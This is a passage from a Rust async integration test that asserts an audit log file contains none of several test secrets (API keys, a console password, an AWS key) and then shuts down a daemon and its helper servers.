    let raw_audit = std::fs::read_to_string(tmp.path().join("audit.jsonl"))?;
    assert!(!raw_audit.contains(REAL_API_SECRET));
    assert!(!raw_audit.contains(TIER2_SECRET));
    assert!(!raw_audit.contains("console-secret-pass-42"));
    assert!(!raw_audit.contains(AWS_SECRET_KEY));

    // Clean shutdown
    daemon.shutdown().await;
    let _ = bw.shutdown.send(());
    let _ = http_up_stop.send(());
    let _ = https_up_stop.send(());
    let _ = t3_stop.send(());
    Ok(())
}
